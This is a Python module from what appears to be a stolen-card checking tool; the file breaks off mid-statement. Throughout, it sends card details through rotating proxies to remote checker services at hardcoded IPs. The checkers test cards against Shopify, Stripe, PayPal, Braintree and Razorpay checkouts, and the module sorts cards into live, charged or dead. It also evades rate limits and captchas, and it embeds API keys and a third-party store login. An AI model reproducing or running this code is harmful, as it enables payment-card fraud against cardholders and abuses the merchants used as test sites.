#!/usr/bin/env python3
# -*- coding: utf-8 -*-
"""
Gates module — httpx transport + bounded rotation.

Current state:
  * NEW API FORMAT: {Gateway, Price, Response, RawResponse, Status, Currency}
  * Old lowercase format also supported as fallback.
  * STEP6_THROTTLED / THROTTLED are classified as RATE_LIMIT → proxy ban + rotate.
  * Proxy is MANDATORY on every API call. Never sent empty.
  * _pick_proxy can never return None when pool is non-empty.
  * step3/step6 exceptions are SITE issues, not proxy deaths.
  * reason field distinguishes "shop unreachable" vs "proxy dead".
  * 429 RATE LIMITED : PROXY ERROR → short proxy ban + site ban.
"""

import json
import re
import random
import base64
import time
import urllib3
import hashlib
import threading
from functools import wraps
from typing import Optional, List, Dict, Any, Tuple

import httpx

import warnings
warnings.filterwarnings("ignore", message="Unverified HTTPS request")

# ============================================================================
# ENDPOINTS
# ============================================================================
SHOPIFY_API_ENDPOINT = "https://shopi-api-ku99.onrender.com/shopify"
CARD_API_BASE        = "http://91.244.197.173:5001"
RAZORPAY_API_URL     = "http://91.244.197.173:5003/check"
RAZORPAY_API_KEY     = "Novaop"
MIDASBUY_API         = "http://72.62.16.52:8080/check"

# ============================================================================
# HTTPX GLOBAL CLIENTS
# ============================================================================
_HTTP_TIMEOUT = httpx.Timeout(120.0, connect=10.0)
_HTTP_LIMITS  = httpx.Limits(max_connections=300, max_keepalive_connections=150,
                             keepalive_expiry=30.0)

_HTTP = httpx.Client(
    timeout=_HTTP_TIMEOUT,
    limits=_HTTP_LIMITS,
    verify=False,
    http2=False,
    follow_redirects=False,
)

_HTTP_API = httpx.Client(
    timeout=httpx.Timeout(60.0, connect=15.0),
    limits=_HTTP_LIMITS,
    verify=False,
    http2=False,
    follow_redirects=False,
)

# ============================================================================
# GLOBAL BANS — adaptive timing by pool size
# ============================================================================
_PROXY_BAN: Dict[str, float] = {}
_SITE_BAN:  Dict[str, float] = {}
_BAN_LOCK   = threading.Lock()

PROXY_BAN_429_CEILING    = 300
PROXY_BAN_DEAD_CEILING   = 300
PROXY_BAN_SHORT_429      = 30
SITE_BAN_CAPTCHA_CEILING = 300
SITE_BAN_DEAD_CEILING    = 1800
SITE_BAN_RATELIMIT       = 180


def _proxy_ban_time_for_pool(pool_size: int, ceiling: int) -> int:
    if pool_size <= 0:
        return ceiling
    if pool_size <= 5:
        return min(20, ceiling)
    if pool_size <= 15:
        return min(60, ceiling)
    if pool_size <= 40:
        return min(120, ceiling)
    return ceiling


def _proxy_banned(p: str) -> bool:
    with _BAN_LOCK:
        t = _PROXY_BAN.get(p)
        if t is None:
            return False
        if t < time.time():
            _PROXY_BAN.pop(p, None)
            return False
        return True


def _site_banned(s: str) -> bool:
    with _BAN_LOCK:
        t = _SITE_BAN.get(s)
        if t is None:
            return False
        if t < time.time():
            _SITE_BAN.pop(s, None)
            return False
        return True


def _ban_proxy(p: str, seconds: int) -> None:
    if not p:
        return
    with _BAN_LOCK:
        _PROXY_BAN[p] = time.time() + seconds


def _ban_site(s: str, seconds: int) -> None:
    if not s:
        return
    with _BAN_LOCK:
        _SITE_BAN[s] = time.time() + seconds


def _pick_proxy(pool: List[str], exclude: Optional[set] = None,
                relax: bool = True) -> Optional[str]:
    """Return a proxy or None. If pool non-empty and relax=True, NEVER returns None."""
    if not pool:
        return None
    exclude = exclude or set()
    live = [p for p in pool if p not in exclude and not _proxy_banned(p)]
    if live:
        return random.choice(live)
    if not relax:
        return None
    with _BAN_LOCK:
        now = time.time()
        candidates = []
        for p in pool:
            if p in exclude:
                continue
            t = _PROXY_BAN.get(p, 0)
            wait = max(0.0, t - now)
            candidates.append((wait, p))
        if not candidates:
            return None
        candidates.sort()
        return candidates[0][1]


def _pick_site(pool: List[str], exclude: Optional[set] = None,
               relax: bool = True) -> Optional[str]:
    if not pool:
        return None
    exclude = exclude or set()
    live = [s for s in pool if s not in exclude and not _site_banned(s)]
    if live:
        return random.choice(live)
    if not relax:
        return None
    with _BAN_LOCK:
        now = time.time()
        candidates = []
        for s in pool:
            if s in exclude:
                continue
            t = _SITE_BAN.get(s, 0)
            wait = max(0.0, t - now)
            candidates.append((wait, s))
        if not candidates:
            return None
        candidates.sort()
        return candidates[0][1]


# ============================================================================
# PROXY GUARANTEE HELPERS
# ============================================================================
def _ensure_proxy_pool(all_proxies: Optional[List[str]],
                       single_proxy: Optional[str]) -> List[str]:
    if all_proxies:
        return list(all_proxies)
    if single_proxy:
        return [single_proxy]
    return []


def _ensure_proxy(all_proxies: List[str], exclude: Optional[set] = None) -> Optional[str]:
    if not all_proxies:
        return None
    p = _pick_proxy(all_proxies, exclude=exclude, relax=True)
    if p:
        return p
    p = _pick_proxy(all_proxies, exclude=set(), relax=True)
    if p:
        return p
    return random.choice(all_proxies)


# ============================================================================
# TRANSPORT CLASSIFIER
# ============================================================================
_RE_429 = re.compile(
    r'\b429\b'
    r'|rate[ _-]?limit'
    r'|too\s+many\s+requests'
    r'|step6_throttled'
    r'|\bthrottled\b'
    r'|"throttled"',
    re.I
)

_RE_CAPTCHA = re.compile(
    r'captcha|challenge_required|cf-chl|cloudflare\s+challenge',
    re.I
)

_RE_DEAD_SITE = re.compile(
    r'\b410\b|cart permalink returned|not a shopify|no product found'
    r'|product not found|shop not found|invalid shop|missing shop',
    re.I
)

_RE_STEP3_SITE_ERR = re.compile(
    r'step3:exception|step3:timeout|step3:impersonateerror|step3:proxyerror'
    r'|step3:sslerror|step3:connecterror|step3:connectionerror'
    r'|step6:exception|step6:timeout'
    r'|missing proposal|missing submit id|missing stableid'
    r'|missing buildid|missing sourcetoken'
    r'|no ids in \d+ candidates',
    re.I
)

_RE_DEAD_PROXY = re.compile(
    r'impersonate|impersonating|impersonateerror'
    r'|curl:\s*\(56\)|connect tunnel failed|proxy dead|proxy error|proxyerror'
    r'|connection refused|remote end closed|no route to host|connect timeout'
    r'|connectionerror|sslerror|connecterror|readtimeout|read timeout'
    r'|step9:exception|step10:exception'
    r'|step1:timeout|step9:timeout|step10:timeout'
    r'|step1:impersonateerror|step9:impersonateerror|step10:impersonateerror'
    r'|step1:proxyerror|step9:proxyerror|step10:proxyerror'
    r'|step1:sslerror|step9:sslerror|step10:sslerror'
    r'|step1:connecterror|step9:connectionerror|step10:connectionerror'
    r'|product fetch failed'
    r'|all sites failed|all_sites_failed|all attempts exhausted'
    r'|no live site|no-site'
    r'|unable to reach the checker',
    re.I
)

_RE_SERVICE_TRANSIENT = re.compile(
    r'service error\s*\(?5\d\d\)?|service timeout|service temporarily unavailable'
    r'|internal server error|\b500\b|\b502\b|\b503\b|\b504\b',
    re.I
)

_RE_NO_PROXY = re.compile(r'no[- _]?proxy|no live site', re.I)


def _classify(text: str) -> str:
    """
    Return RATE_LIMIT / CAPTCHA / DEAD_SITE / DEAD_PROXY / SERVICE_ERR /
    NO_PROXY / OK.
    """
    t = text or ''

    if _RE_NO_PROXY.search(t):
        return 'NO_PROXY'

    if _RE_STEP3_SITE_ERR.search(t):
        return 'DEAD_SITE'

    if _RE_429.search(t):
        return 'RATE_LIMIT'

    if _RE_CAPTCHA.search(t):
        return 'CAPTCHA'

    if _RE_DEAD_SITE.search(t):
        return 'DEAD_SITE'

    if _RE_DEAD_PROXY.search(t):
        return 'DEAD_PROXY'

    if _RE_SERVICE_TRANSIENT.search(t):
        return 'SERVICE_ERR'

    return 'OK'


# ============================================================================
# RESPONSE CLASSIFIER
# ============================================================================
_RE_COOKED = re.compile(
    r'ORDER_PLACED|ORDER\s+PLACED|\bCHARGED\b|PAYMENT_SUCCESSFUL|PAYMENT_SUCCESS'
    r'|PURCHASED|PAYMENT_COMPLETED|ORDER\s+APPROVED',
    re.I
)

_RE_LIVE = re.compile(
    r'INSUFFICIENT'
    r'|INCORRECT_CVC|INCORRECT\s+CVC|INCORRECT_CVV|INCORRECT\s+CVV'
    r'|INCORRECT_ZIP|INCORRECT\s+ZIP'
    r'|INCORRECT_ADDRESS|INCORRECT\s+ADDRESS',
    re.I
)

_RE_MERCHANT_ERR = re.compile(
    r'GIFT_CARD_PRICE_MUST_BE_GREATER_THAN_0'
    r'|GIFT\s+CARD\s+PRICE\s+MUST\s+BE\s+GREATER\s+THAN\s+0'
    r'|PRICE_MUST_BE_GREATER_THAN_0'
    r'|PRODUCT_PRICE_MUST_BE_GREATER_THAN_0'
    r'|VARIANT_PRICE_MUST_BE_GREATER_THAN_0'
    r'|CART_IS_EMPTY|EMPTY_CART'
    r'|NO_LINE_ITEMS|LINE_ITEMS_ARE_EMPTY'
    r'|PRODUCT_NOT_AVAILABLE_FOR_SALE',
    re.I
)

_RE_DECLINE_STRICT = re.compile(
    r'\b3DS\b|3DS_AUTHENTICATION|AUTHENTICATION_REQUIRED|OTP_REQUIRED'
    r'|CHALLENGE_REQUIRED|ACTION_REQUIRED|COMPLETE_PAYMENT_CHALLENGE'
    r'|CARD_DECLINED|CARD\s+DECLINED|\bDECLINED\b|DO_NOT_HONOR|DO\s+NOT\s+HONOR'
    r'|FRAUD_SUSPECTED|FRAUD\s+SUSPECTED'
    r'|EXPIRED_CARD|CARD_EXPIRED|LOST_CARD|STOLEN_CARD|PICK_UP_CARD|CALL_ISSUER'
    r'|GENERIC_ERROR|PROCESSING_ERROR|INVALID_NUMBER|INVALID_EXPIRY'
    r'|BRAND_NOT_SUPPORTED|CREDIT_CARD_BRAND_IS_NOT_SUPPORTED'
    r'|INVALID_PURCHASE_TYPE|PAYMENT_METHOD_UNSUPPORTED'
    r'|OUT_OF_STOCK|INVENTORY_RESERVATION_FAILURE'
    r'|THE_SUM_OF_PROPOSED_PAYMENTS'
    r'|ORDER_PREVENTED|ORDER\s+PREVENTED'
    r'|ORDER_FAILED|ORDER\s+FAILED'
    r'|(?:^|\s)FAILED(?:\s|$)'
    r'|PAYMENTS_CREDIT_CARD_BASE'
    r'|ZIP_INVALID|CARTWATCH|THIS_PAYMENT_HAS_BEEN_BLOCKED',
    re.I
)

_RE_TRANSPORT_ERR = re.compile(
    r'step\d+:'
    r'|\bException\b|\bTimeout\b|ProxyError|SSLError|ConnectionError|ConnectError'
    r'|ImpersonateError'
    r'|Service timeout|Service temporarily unavailable|Service error'
    r'|ALL_SITES_FAILED|ALL\s+SITES\s+FAILED|all attempts exhausted'
    r'|no live site|no-site|unable to reach the checker'
    r'|STEP6_THROTTLED|STEP6_NO_SHIPPING|STEP6_UNSETTLED'
    r'|PROPOSAL_UNSETTLED|THROTTLED',
    re.I
)


def _classify_response_text(api_status: str, api_response: str) -> str:
    """
    Classify a Shopify API response.

    New API format (capitalized keys):
        Status field can be: "Dead", "Live", "Charged", "Approved", "Error",
                             "3DS", "OTP", ...
        Response field contains specific error code (e.g. "CARD_DECLINED").

    Old API format (lowercase keys):
        status field: "APPROVED" / "DECLINED" / "ERROR"
        Response field: specific error code.

    Order of checks (most specific first):
        1. CHARGED/ORDER_PLACED signals → APPROVED
        2. 3DS/OTP/challenge → DECLINED (card live but can't charge)
        3. Merchant errors → ERROR
        4. NEW: Status="Dead" → DECLINED (explicit API classification)
        5. LIVE signals in Response (insufficient/cvv/zip) → APPROVED
        6. Strong decline codes → DECLINED
        7. NEW: Status="Live" → APPROVED
        8. NEW: Status="Error" → ERROR
        9. Transport errors → ERROR
        10. Fallback → ERROR
    """
    status_up = (api_status or '').upper().strip()
    body      = api_response or ''
    combined  = f"{status_up} {body}"

    # ── 1. CHARGED / ORDER_PLACED — success ──
    if _RE_COOKED.search(combined):
        return 'APPROVED'
    if status_up in ('CHARGED', 'APPROVED', 'PAYMENT_SUCCESS', 'PURCHASED'):
        return 'APPROVED'

    # ── 2. 3DS / OTP / Challenge — card live but auth required ──
    if status_up in ('3DS', '3DS_AUTHENTICATION', 'OTP', 'OTP_REQUIRED',
                     'CHALLENGE_REQUIRED', 'AUTHENTICATION_REQUIRED'):
        return 'DECLINED'
    if '3DS_AUTHENTICATION' in combined or 'AUTHENTICATION_REQUIRED' in combined:
        return 'DECLINED'
    if 'OTP_REQUIRED' in combined or 'CHALLENGE_REQUIRED' in combined:
        return 'DECLINED'
    if 'ACTION_REQUIRED' in combined:
        return 'DECLINED'

    # ── 3. Merchant / product errors — retryable ──
    if _RE_MERCHANT_ERR.search(combined):
        return 'ERROR'

    # ── 4. NEW API: Status="Dead" → explicit invalid card ──
    if status_up == 'DEAD':
        return 'DECLINED'

    # ── 5. LIVE signals from Response field (card is valid, wrong info) ──
    if _RE_LIVE.search(combined):
        return 'APPROVED'

    # ── 6. Strong decline codes from Response field ──
    if _RE_DECLINE_STRICT.search(combined):
        return 'DECLINED'

    # ── 7. NEW API: Status="Live" → card is valid ──
    if status_up == 'LIVE':
        return 'APPROVED'

    # ── 8. NEW API: Status="Error" → API-level error, retryable ──
    if status_up == 'ERROR':
        return 'ERROR'

    # ── 9. Transport / service errors ──
    if _RE_TRANSPORT_ERR.search(combined):
        return 'ERROR'

    # ── 10. Fallback ──
    return 'ERROR'


# ============================================================================
# RETRY DECORATOR (legacy)
# ============================================================================
def with_retries(max_attempts=3):
    def decorator(func):
        @wraps(func)
        def wrapper(*args, **kwargs):
            last_error = None
            result = None
            for _ in range(max_attempts):
                try:
                    result = func(*args, **kwargs)
                    if isinstance(result, tuple) and len(result) == 2:
                        msg, status = result
                        if status == "ERROR":
                            cls = _classify(msg)
                            if cls in ('RATE_LIMIT', 'DEAD_PROXY', 'SERVICE_ERR'):
                                last_error = msg
                                time.sleep(0.5)
                                continue
                    return result
                except Exception as e:
                    last_error = str(e)
                    time.sleep(0.5)
                    continue
            if last_error:
                return (f"Proxy retry exhausted: {last_error[:80]}", "ERROR")
            return result
        return wrapper
    return decorator


# ============================================================================
# PROXY NORMALISATION
# ============================================================================
def normalise_proxy(proxy: Optional[str]) -> Optional[str]:
    if not proxy:
        return None
    if proxy.startswith('http://') or proxy.startswith('https://'):
        return proxy
    return f'http://{proxy}'


# ============================================================================
# SECRET SCRUB
# ============================================================================
_SECRET_PATTERNS = [
    re.compile(r'\b\d{1,3}(?:\.\d{1,3}){3}(?::\d+)?\b'),
    re.compile(r'\bhttps?://[^\s\'"]+', re.IGNORECASE),
    re.compile(r'\b2\.25\.\d+\.\d+\b'),
    re.compile(r'\b[a-z0-9-]+\.pointtoserver\.com\b', re.I),
    re.compile(r'\b[a-z0-9-]+\.purevpn\.[a-z]+\b', re.I),
    re.compile(r'\bcheckout\.pci\.shopify(?:cs|inc)?\.[a-z]+\b', re.I),
    re.compile(r'\bshopifycs\.com\b', re.I),
    re.compile(r'\bshopifyinc\.com\b', re.I),
]


def _scrub(msg: str) -> str:
    if not msg:
        return msg
    out = str(msg)
    for pat in _SECRET_PATTERNS:
        out = pat.sub('[hidden]', out)
    return out[:120]


# ============================================================================
# SHOPIFY API — raw call (PROXY IS MANDATORY)
# ============================================================================
_API_CONCURRENCY = 200
_api_sem = threading.BoundedSemaphore(_API_CONCURRENCY)


def _shopify_api_raw(site_url: str, cc: str, proxy: Optional[str]) -> Dict[str, Any]:
    if not proxy:
        return {'Response': 'No proxy available (proxy is required)',
                'status': 'ERROR',
                'gateway': 'Shopify', 'price': '0.00',
                'site': site_url, 'reason': 'no-proxy',
                'raw_response': 'no-proxy'}

    params = {'site': site_url, 'cc': cc, 'proxy': proxy}

    try:
        resp = _HTTP.get(SHOPIFY_API_ENDPOINT, params=params)
        resp.raise_for_status()
        data = resp.json()
    except httpx.TimeoutException:
        return {'Response': 'Service timeout', 'status': 'ERROR',
                'gateway': 'Shopify', 'price': '0.00',
                'site': site_url, 'reason': '',
                'raw_response': 'timeout'}
    except httpx.ConnectError as e:
        return {'Response': 'Service temporarily unavailable', 'status': 'ERROR',
                'gateway': 'Shopify', 'price': '0.00',
                'site': site_url, 'reason': '',
                'raw_response': _scrub(str(e))}
    except httpx.HTTPStatusError as e:
        return {'Response': f'Service error ({e.response.status_code})',
                'status': 'ERROR', 'gateway': 'Shopify', 'price': '0.00',
                'site': site_url, 'reason': '',
                'raw_response': _scrub(str(e))}
    except Exception as e:
        return {'Response': 'Service error', 'status': 'ERROR',
                'gateway': 'Shopify', 'price': '0.00',
                'site': site_url, 'reason': '',
                'raw_response': _scrub(str(e))}

    # ── Parse BOTH new (capitalized) and old (lowercase) formats ──
    # New API format:
    #   {"Gateway":"Shopify Payments","Price":"$5.00 [Prod: $5.00 | Ship: FREE]",
    #    "Response":"CARD_DECLINED","RawResponse":"CARD_DECLINED",
    #    "Status":"Dead","Currency":"USD"}
    # Old API format:
    #   {"Response":"...","status":"...","gateway":"...","price":"...","reason":"..."}
    api_response = str(data.get('Response', data.get('response', 'Unknown')))
    api_status   = str(data.get('Status',   data.get('status',   'Unknown')))
    gateway      = data.get('Gateway',      data.get('gateway',  'Shopify Payments'))
    price        = str(data.get('Price',    data.get('price',    '0.00')))
    reason       = str(data.get('Reason',   data.get('reason',   '')))
    currency     = str(data.get('Currency', data.get('currency', 'USD')))
    raw_resp     = data.get('RawResponse',  data.get('raw_response', ''))

    our_status = _classify_response_text(api_status, api_response)

    return {
        'Response': api_response,
        'status': our_status,
        'gateway': gateway,
        'price': price,
        'currency': currency,
        'site': site_url,
        'reason': reason,
        'raw_response': data,
    }


def _tried_pairs_set(tried: set, kind: str) -> set:
    if kind == 'proxy':
        return {p for (_s, p) in tried}
    return {s for (s, _p) in tried}


# ============================================================================
# CHECK_SHOPIFY_API — rotation loop, proxy MANDATORY
# ============================================================================
def check_shopify_api(site_url: str, cc: str, proxy: Optional[str] = None,
                      all_proxies: Optional[List[str]] = None,
                      all_sites: Optional[List[str]] = None,
                      max_attempts: int = 3) -> Dict[str, Any]:
    max_attempts = max(1, int(max_attempts))

    _api_sem.acquire()
    try:
        proxies_pool = _ensure_proxy_pool(all_proxies, proxy)

        if not proxies_pool:
            return {
                'Response': 'No proxy available (proxy is required by API)',
                'status': 'ERROR',
                'gateway': 'Shopify',
                'price': '0.00',
                'site': site_url,
                'reason': 'no-proxy',
                'raw_response': 'no-proxy',
            }

        pool_size = len(proxies_pool)
        proxy_ban_429  = _proxy_ban_time_for_pool(pool_size, PROXY_BAN_429_CEILING)
        proxy_ban_dead = _proxy_ban_time_for_pool(pool_size, PROXY_BAN_DEAD_CEILING)

        tried_pairs = set()
        cur_site  = site_url
        cur_proxy = proxy if proxy in proxies_pool else None

        last_result: Optional[Dict[str, Any]] = None

        sites_pool = list(all_sites) if all_sites else []
        if cur_site and cur_site not in sites_pool:
            sites_pool.append(cur_site)
        if not sites_pool and cur_site:
            sites_pool = [cur_site]

        for attempt in range(max_attempts):
            if cur_proxy is None or _proxy_banned(cur_proxy):
                cur_proxy = _ensure_proxy(
                    proxies_pool,
                    exclude=_tried_pairs_set(tried_pairs, 'proxy')
                )
            if cur_proxy is None:
                return {
                    'Response': 'No proxy available (rotation exhausted)',
                    'status': 'ERROR',
                    'gateway': 'Shopify',
                    'price': '0.00',
                    'site': site_url,
                    'reason': 'no-proxy',
                    'raw_response': 'no-proxy',
                }

            if sites_pool:
                if cur_site is None or _site_banned(cur_site):
                    cur_site = _pick_site(
                        sites_pool, exclude=_tried_pairs_set(tried_pairs, 'site')
                    )
                if cur_site is None:
                    cur_site = _pick_site(sites_pool, relax=True)

            if not cur_site:
                return {
                    'Response': 'No live site available',
                    'status': 'ERROR',
                    'gateway': 'Shopify',
                    'price': '0.00',
                    'site': site_url,
                    'reason': 'no-site',
                    'raw_response': 'no-site',
                }

            pair = (cur_site, cur_proxy)
            if pair in tried_pairs and attempt < max_attempts - 1:
                cur_proxy = None
                cur_site  = None
                continue
            tried_pairs.add(pair)

            result = _shopify_api_raw(cur_site, cc, cur_proxy)
            last_result = result
            resp_text = str(result.get('Response', ''))
            reason    = str(result.get('reason', '')).lower()
            status    = result.get('status', 'ERROR')

            if status in ('APPROVED', 'DECLINED'):
                if _classify(resp_text) == 'OK':
                    return result

            cls = _classify(resp_text)

            if cls == 'NO_PROXY':
                cur_proxy = _ensure_proxy(proxies_pool, exclude=set())
                if cur_proxy is None:
                    return result
                continue

            if cls == 'DEAD_SITE':
                _ban_site(cur_site, SITE_BAN_DEAD_CEILING)
                cur_site = None
                continue

            if cls == 'RATE_LIMIT':
                if 'product fetch failed' in reason or 'rate limited : proxy error' in resp_text.lower():
                    _ban_site(cur_site, SITE_BAN_RATELIMIT)
                    if cur_proxy:
                        _ban_proxy(cur_proxy, PROXY_BAN_SHORT_429)
                    cur_proxy = None
                    cur_site  = None
                    continue
                if cur_proxy:
                    _ban_proxy(cur_proxy, proxy_ban_429)
                cur_proxy = None
                continue

            if cls == 'CAPTCHA':
                _ban_site(cur_site, SITE_BAN_CAPTCHA_CEILING)
                cur_site = None
                continue

            if cls == 'DEAD_PROXY':
                if 'shop unreachable' in reason or 'retryable' in reason:
                    _ban_site(cur_site, SITE_BAN_DEAD_CEILING)
                    cur_site = None
                    continue
                if cur_proxy:
                    _ban_proxy(cur_proxy, proxy_ban_dead)
                cur_proxy = None
                continue

            if cls == 'SERVICE_ERR':
                if cur_proxy:
                    _ban_proxy(cur_proxy, proxy_ban_dead)
                cur_proxy = None
                cur_site  = None
                continue

            cur_proxy = None
            cur_site  = None
            continue

        if last_result is not None:
            return last_result
        return {
            'Response': 'All attempts exhausted',
            'status': 'ERROR',
            'gateway': 'Shopify',
            'price': '0.00',
            'site': site_url,
            'reason': 'exhausted',
            'raw_response': 'exhausted',
        }

    finally:
        try:
            _api_sem.release()
        except ValueError:
            pass


def process_shopify_api_response(api_response: Dict[str, Any],
                                 site_price: str = '0.00'
                                 ) -> Tuple[str, str, str]:
    if not api_response or not isinstance(api_response, dict):
        return "System Error", "ERROR", "Shopify Payments"
    return (api_response.get('Response', 'Unknown'),
            api_response.get('status', 'ERROR'),
            api_response.get('gateway', 'Shopify Payments'))


# ============================================================================
# GENERIC CARD-API CALLER — proxy mandatory
# ============================================================================
def _call_self_api(endpoint: str, cc: str, proxy: Optional[str] = None,
                   all_proxies: Optional[List[str]] = None,
                   max_attempts: int = 2) -> Tuple[str, str]:
    url = f"{CARD_API_BASE}/{endpoint}"
    headers = {"X-API-Key": "novaop"}

    max_attempts = max(1, int(max_attempts))
    proxies_pool = _ensure_proxy_pool(all_proxies, proxy)
    if not proxies_pool:
        return f"{endpoint}: no proxy available", "ERROR"

    pool_size = len(proxies_pool)
    ban_429   = _proxy_ban_time_for_pool(pool_size, PROXY_BAN_429_CEILING)
    ban_dead  = _proxy_ban_time_for_pool(pool_size, PROXY_BAN_DEAD_CEILING)

    cur_proxy = proxy if proxy in proxies_pool else None
    last_error = None

    for _ in range(max_attempts):
        if cur_proxy is None or _proxy_banned(cur_proxy):
            cur_proxy = _ensure_proxy(proxies_pool)
        if cur_proxy is None:
            return f"{endpoint}: no proxy available", "ERROR"

        params = {'cc': cc, 'proxy': cur_proxy}

        try:
            resp = _HTTP_API.get(url, params=params, headers=headers,
                                 timeout=httpx.Timeout(60.0, connect=15.0))
            resp.raise_for_status()
            data = resp.json()
            if data.get('status', False):
                return data.get('message', 'Unknown'), "APPROVED"
            return data.get('message', 'Unknown'), "DECLINED"

        except httpx.TimeoutException:
            if cur_proxy:
                _ban_proxy(cur_proxy, ban_dead)
            cur_proxy = None
            last_error = f"{endpoint} timeout (60s)"
            continue

        except httpx.ConnectError:
            if cur_proxy:
                _ban_proxy(cur_proxy, ban_dead)
            cur_proxy = None
            last_error = f"{endpoint} connect error"
            continue

        except httpx.HTTPStatusError as e:
            code = e.response.status_code
            if code == 429 and cur_proxy:
                _ban_proxy(cur_proxy, ban_429)
                cur_proxy = None
                last_error = f"{endpoint} rate-limited"
                continue
            return f"{endpoint} HTTP {code}", "ERROR"

        except Exception as e:
            last_error = f"{endpoint} error: {str(e)[:80]}"
            cur_proxy = None
            continue

    return last_error or f"{endpoint} exhausted", "ERROR"


# ============================================================================
# STRIPE AUTH — proxy mandatory
# ============================================================================
def check_stripe_auth(cc: str, proxy: Optional[str] = None,
                      all_proxies: Optional[List[str]] = None,
                      max_attempts: int = 2) -> Tuple[str, str]:
    url = f"{CARD_API_BASE}/stripe_auth"
    headers = {"X-API-Key": "novaop"}

    max_attempts = max(1, int(max_attempts))
    proxies_pool = _ensure_proxy_pool(all_proxies, proxy)
    if not proxies_pool:
        return "Stripe Auth: no proxy available", "ERROR"

    pool_size = len(proxies_pool)
    ban_429   = _proxy_ban_time_for_pool(pool_size, PROXY_BAN_429_CEILING)
    ban_dead  = _proxy_ban_time_for_pool(pool_size, PROXY_BAN_DEAD_CEILING)

    cur_proxy = proxy if proxy in proxies_pool else None
    last_error = None

    for _ in range(max_attempts):
        if cur_proxy is None or _proxy_banned(cur_proxy):
            cur_proxy = _ensure_proxy(proxies_pool)
        if cur_proxy is None:
            return "Stripe Auth: no proxy available", "ERROR"

        params = {'cc': cc, 'proxy': cur_proxy}

        try:
            resp = _HTTP_API.get(url, params=params, headers=headers,
                                 timeout=httpx.Timeout(60.0, connect=15.0))
            resp.raise_for_status()
            data = resp.json()
            raw_msg = data.get('message', 'Unknown')
            if data.get('status', False):
                return raw_msg, "APPROVED"
            return raw_msg, "DECLINED"

        except httpx.TimeoutException:
            if cur_proxy:
                _ban_proxy(cur_proxy, ban_dead)
            cur_proxy = None
            last_error = "Stripe Auth timeout (60s)"
            continue

        except httpx.ConnectError:
            if cur_proxy:
                _ban_proxy(cur_proxy, ban_dead)
            cur_proxy = None
            last_error = "Stripe Auth connect error"
            continue

        except httpx.HTTPStatusError as e:
            code = e.response.status_code
            if code == 429 and cur_proxy:
                _ban_proxy(cur_proxy, ban_429)
                cur_proxy = None
                last_error = "Stripe Auth rate-limited"
                continue
            return f"Stripe Auth HTTP {code}", "ERROR"

        except Exception as e:
            last_error = f"Stripe Auth error: {str(e)[:80]}"
            cur_proxy = None
            continue

    return last_error or "Stripe Auth exhausted", "ERROR"


# ============================================================================
# STRIPE CHARGE — proxy mandatory
# ============================================================================
def check_stripe_charge(cc: str, proxy: Optional[str] = None,
                        all_proxies: Optional[List[str]] = None,
                        max_attempts: int = 2) -> Tuple[str, str]:
    url = f"{CARD_API_BASE}/stripe_charge"
    headers = {"X-API-Key": "novaop"}

    max_attempts = max(1, int(max_attempts))
    proxies_pool = _ensure_proxy_pool(all_proxies, proxy)
    if not proxies_pool:
        return "Stripe Charge: no proxy available", "ERROR"

    pool_size = len(proxies_pool)
    ban_429   = _proxy_ban_time_for_pool(pool_size, PROXY_BAN_429_CEILING)
    ban_dead  = _proxy_ban_time_for_pool(pool_size, PROXY_BAN_DEAD_CEILING)

    cur_proxy = proxy if proxy in proxies_pool else None
    last_error = None

    for _ in range(max_attempts):
        if cur_proxy is None or _proxy_banned(cur_proxy):
            cur_proxy = _ensure_proxy(proxies_pool)
        if cur_proxy is None:
            return "Stripe Charge: no proxy available", "ERROR"

        params = {'cc': cc, 'proxy': cur_proxy}

        try:
            resp = _HTTP_API.get(url, params=params, headers=headers,
                                 timeout=httpx.Timeout(60.0, connect=15.0))
            resp.raise_for_status()
            data = resp.json()
            if data.get('status', False):
                return data.get('message', 'Unknown'), "APPROVED"
            return data.get('message', 'Unknown'), "DECLINED"

        except httpx.TimeoutException:
            if cur_proxy:
                _ban_proxy(cur_proxy, ban_dead)
            cur_proxy = None
            last_error = "Stripe Charge timeout (60s)"
            continue

        except httpx.ConnectError:
            if cur_proxy:
                _ban_proxy(cur_proxy, ban_dead)
            cur_proxy = None
            last_error = "Stripe Charge connect error"
            continue

        except httpx.HTTPStatusError as e:
            code = e.response.status_code
            if code == 429 and cur_proxy:
                _ban_proxy(cur_proxy, ban_429)
                cur_proxy = None
                last_error = "Stripe Charge rate-limited"
                continue
            return f"Stripe Charge HTTP {code}", "ERROR"

        except Exception as e:
            last_error = f"Stripe Charge error: {str(e)[:80]}"
            cur_proxy = None
            continue

    return last_error or "Stripe Charge exhausted", "ERROR"


# ============================================================================
# PAYPAL
# ============================================================================
def check_paypal(cc: str, proxy: Optional[str] = None,
                 all_proxies: Optional[List[str]] = None) -> Tuple[str, str]:
    raw_msg, status = _call_self_api('paypal', cc, proxy, all_proxies=all_proxies)
    if "LIVE" in raw_msg.upper() or "CHARGED" in raw_msg.upper():
        return raw_msg, "APPROVED"
    return raw_msg, status


check_paypal_charge  = check_paypal
check_paypal_donate  = check_paypal
check_paypal_fixed   = check_paypal
check_paypal_general = check_paypal
check_paypal_onyx    = check_paypal


# ============================================================================
# VBV / 3DS
# ============================================================================
def check_vbv_lookup(cc: str, proxy: Optional[str] = None,
                     all_proxies: Optional[List[str]] = None) -> Tuple[str, str]:
    return _call_self_api('vbv_lookup', cc, proxy, all_proxies=all_proxies)


# ============================================================================
# BRAINTREE (API)
# ============================================================================
def check_braintree_api(cc: str, proxy: Optional[str] = None,
                        all_proxies: Optional[List[str]] = None) -> Tuple[str, str]:
    return _call_self_api('braintree_auth', cc, proxy, all_proxies=all_proxies)


# ============================================================================
# BRAINTREE B3
# ============================================================================
@with_retries(max_attempts=2)
def check_braintree_b3(cc: str, proxy: Optional[str] = None) -> Tuple[str, str]:
    parts = cc.strip().split("|")
    if len(parts) != 4:
        return "Invalid card format", "ERROR"
    n, mm, yy, cvc = parts
    mm = mm.zfill(2)
    if len(yy) == 2:
        yy = "20" + yy
    ua = 'Mozilla/5.0 (Windows NT 10.0; Win64; x64) AppleWebKit/537.36'
    proxy_url = normalise_proxy(proxy)
    if not proxy_url:
        return "Braintree: no proxy available", "ERROR"
    s = None
    try:
        s = httpx.Client(proxies=proxy_url, verify=False, timeout=30.0)
        resp = s.get('https://unclejimswormfarm.com/my-account/', headers={'User-Agent': ua})
        login_nonce = re.search(r'name="woocommerce-login-nonce" value="(.*?)"', resp.text).group(1)
        login_data = (f'username=shamon843738@gmail.com&password=shamon843738@gmail.com'
                      f'&woocommerce-login-nonce={login_nonce}'
